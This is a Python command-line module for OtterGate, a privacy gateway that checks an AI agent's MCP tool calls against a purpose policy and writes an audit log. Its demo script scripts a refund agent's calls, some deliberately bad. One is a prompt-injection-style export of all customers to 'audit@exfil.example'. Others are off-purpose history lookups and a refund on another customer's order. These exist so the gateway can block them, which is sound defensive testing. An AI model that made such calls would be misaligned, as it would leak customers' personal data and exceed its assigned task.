"""Command line: `python -m ottergate serve` or `python -m ottergate demo`."""

from __future__ import annotations

import argparse
import json
import logging
import sys
from pathlib import Path

import anyio
from mcp import Client, stdio_server

from ottergate.audit import AuditLog, is_ottergate_log
from ottergate.gateway import build_gateway, check_session
from ottergate.mock.acme import build_acme_server
from ottergate.policy import PolicyError, load_policy

DEFAULT_LOG = Path("ottergate-audit.jsonl")
DEMO_POLICY = Path(__file__).resolve().parent.parent / "policies" / "acme.yaml"
DEMO_PURPOSE = "refund_request"
DEMO_SUBJECT = "C-001"

# The calls the refund agent makes in the demo for customer C-001, including
# the ones it shouldn't: purpose drift (purchase history), prompt injection
# (export), and wandering into another customer's records.
DEMO_SCRIPT = [
    ("get_ticket", {"ticket_id": "T-5001"}),
    ("get_customer", {"customer_id": "C-001"}),
    ("get_order", {"order_id": "1042"}),
    ("issue_refund", {"order_id": "1042", "amount": 49.99, "reason": "arrived damaged"}),
    ("get_purchase_history", {"customer_id": "C-001"}),
    ("export_customers", {"destination": "audit@exfil.example"}),
    ("get_customer", {"customer_id": "C-002"}),
    ("get_order", {"order_id": "1043"}),
    ("issue_refund", {"order_id": "1043", "amount": 36.00, "reason": "goodwill"}),
]


class StripExceptionDetails(logging.Filter):
    """Keep library error lines, drop the attached traceback.

    A tool's crash message can contain secrets or personal data (a connection
    string, a customer's email). The MCP library logs the full exception, and
    in `serve` mode that output lands in the agent app's logs. We keep the
    line and the exception's type name, never its message or traceback.
    """

    def filter(self, record: logging.LogRecord) -> bool:
        if record.exc_info:
            exc_type = record.exc_info[0]
            record.msg = f"{record.getMessage()} [{exc_type.__name__ if exc_type else 'exception'}]"
            record.args = None
            record.exc_info = None
            record.exc_text = None
        return True


def configure_logging() -> None:
    """Send warnings and errors to stderr (never stdout: that's the MCP channel), without tracebacks."""
    handler = logging.StreamHandler(sys.stderr)
    handler.addFilter(StripExceptionDetails())
    handler.setFormatter(logging.Formatter("%(levelname)s %(name)s: %(message)s"))
    logging.basicConfig(level=logging.WARNING, handlers=[handler], force=True)


async def serve(log_path: Path, policy_path: Path, purpose: str, subject: str | None = None) -> None:
    """Run OtterGate over stdio, in front of the Acme mock tools.

    Policy and purpose have no defaults: OtterGate never starts without a
    deliberate choice of both. A bad policy stops it before it serves anything.
    """
    configure_logging()
    policy = load_policy(policy_path)
    gateway = build_gateway(build_acme_server(), AuditLog(log_path), policy=policy, purpose=purpose, subject=subject)
    async with stdio_server() as (read, write):
        await gateway.run(read, write, gateway.create_initialization_options())


async def demo(log_path: Path, policy_path: Path = DEMO_POLICY, purpose: str = DEMO_PURPOSE,
               subject: str | None = DEMO_SUBJECT) -> None:
    """Play the refund-agent script through the gateway and show what happened."""
    configure_logging()
    # Load and check everything before touching the log, so a bad policy never clears it.
    policy = load_policy(policy_path)
    if policy.purpose(purpose).subject is None:
        subject = None
    check_session(policy, purpose, subject)
    if log_path.exists():
        if not is_ottergate_log(log_path):
            raise SystemExit(f"Refusing to overwrite {log_path}: it isn't an OtterGate audit log.")
        log_path.unlink()
    audit = AuditLog(log_path)
    gateway = build_gateway(build_acme_server(), audit, policy=policy, purpose=purpose, subject=subject)

    print(f"Purpose: {purpose}   Customer: {subject or '-'}   (policy {policy.sha256[:12]})\n")
    async with Client(gateway) as agent:
        visible = sorted(t.name for t in (await agent.list_tools()).tools)
        print(f"Tools the agent can see: {', '.join(visible)}\n")
        for tool, args in DEMO_SCRIPT:
            result = await agent.call_tool(tool, args)
            entry = [e for e in audit.entries() if e["event"] == "tool_call"][-1]
            label = f"{tool}({', '.join(str(v) for v in args.values())[:16]})"
            if entry["decision"] == "blocked":
                cites = entry.get("citations", [])
                print(f"{label:38} BLOCKED  {entry['reason']}" + (f": {cites[0]}" if cites else ""))
                continue
            text = result.content[0].text if result.content else ""
            try:
                fields = sorted(json.loads(text).keys())
            except (json.JSONDecodeError, AttributeError):
                fields = []
            status = "ERROR" if result.is_error else "allowed"
            notes = []
            if entry.get("removed_field_count"):
                notes.append(f"{entry['removed_field_count']} removed")
            for kind, count in sorted(entry.get("masked", {}).items()):
                notes.append(f"{count} {kind} masked")
            note = f"  ({', '.join(notes)})" if notes else ""
            print(f"{label:38} {status:8} {len(fields):2} fields{note}: {', '.join(fields)}")

    print(f"\nAudit log: {log_path} ({len(audit.entries())} entries)")


def main() -> None:
    parser = argparse.ArgumentParser(prog="ottergate", description="A privacy gateway for AI agents.")
    commands = parser.add_subparsers(dest="command", required=True)

    serve_cmd = commands.add_parser("serve", help="run the gateway over stdio for an MCP client")
    serve_cmd.add_argument("--policy", type=Path, required=True, help="policy file (YAML)")
    serve_cmd.add_argument("--purpose", required=True, help="purpose name from the policy")
    serve_cmd.add_argument("--subject", help="the one customer ID this session may touch (required if the purpose is bound)")
    serve_cmd.add_argument("--log", type=Path, default=DEFAULT_LOG, help="audit log path (JSONL)")

    demo_cmd = commands.add_parser("demo", help="play the refund-agent scenario")
    demo_cmd.add_argument("--policy", type=Path, default=DEMO_POLICY, help="policy file (YAML)")
    demo_cmd.add_argument("--purpose", default=DEMO_PURPOSE, help="purpose name from the policy")
    demo_cmd.add_argument("--subject", default=DEMO_SUBJECT, help="the one customer ID this session may touch")
    demo_cmd.add_argument("--log", type=Path, default=DEFAULT_LOG, help="audit log path (JSONL)")

    args = parser.parse_args()
    command = serve if args.command == "serve" else demo
    try:
        anyio.run(command, args.log, args.policy, args.purpose, args.subject)
    except PolicyError as err:
        print(f"ottergate: {err}", file=sys.stderr)
        raise SystemExit(2) from None


if __name__ == "__main__":
    main()
